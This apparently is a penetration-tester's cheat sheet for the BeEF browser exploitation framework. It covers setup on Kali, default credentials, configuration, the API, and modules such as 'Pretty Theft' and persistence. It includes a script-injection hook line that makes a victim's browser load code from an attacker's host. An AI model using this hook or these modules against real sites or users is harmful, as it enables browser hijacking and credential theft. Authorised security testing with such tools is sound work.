# Introduction

+ BeEF (Browser Exploitation Framework) is a tool that hooks web browsers and lets you control them from a central web UI.
+ Once hooked, you can fingerprint the victim browser, run command modules (social engineering, network scanning via JS, CSRF proxies), and observe keystrokes/DOM changes.
+ Hooking works by making the victim load `hook.js` — via XSS, MITM, or a link they click.
+ Runs a Ruby (rvm) server; Kali ships it preconfigured as the `beef-xss` service.

# Commands

1. **Start BeEF on Kali:**
```bash
$ sudo beef-xss
```
+ Web UI is at `http://127.0.0.1:3000/ui/panel` — default credentials `beef:beef` (change them in `config.yaml`).

2. **Launch the bundled hook page on a victim browser:** BeEF itself serves a demo at:
```bash
$ http://127.0.0.1:3000/demos/basic.html
```
+ Visit it from a target browser to hook it instantly for testing.

3. **Hook a browser via script injection (in any page you can inject):**
```html
<script src="http://HOST:3000/hook.js"></script>
```
+ Replace `HOST` with your machine's routable IP/hostname as seen from the victim.

4. **Point BeEF at a different IP for hooks (config edit):**
```bash
$ sudo nano /etc/beef-xss/config.yaml
```
+ Change `host:` and `public:` under the `beef` block so hook URLs resolve correctly from the LAN/internet.

5. **Run command modules from the UI:** pick a hooked browser in the panel, open the *Commands* tab, choose a module (e.g. "Pretty Theft", "Get Geolocation") and hit *Execute*.

## Options

+ RESTful API is served at `/api/` — useful for scripted hooking (token auth via API key in config.yaml).
+ `ui panel` path: always `/ui/panel` on port 3000 by default; browser and attacker both connect here.
+ Extensions: enable/disable modules (_metasploit_, _requester_, _proxy_) in `config.yaml` under `extension:`.

## Notes

+ Modern browsers block mixed content — if the page is HTTPS, hosting `http://host:3000/hook.js` will fail silently; consider a TLS-enabled BeEF or MITM.
+ Keep sessions alive: hooked zombies expire when tabs close, so plan persistence modules early.
+ Change default `beef:beef` creds before any engagement — the UI is exposed on port 3000.
+ Kali: `apt install beef-xss`.
+ Arch: install Ruby-3.x manually and `git clone https://github.com/beefproject/beef`, then `./install` inside the folder — no packaged AUR build is reliable.
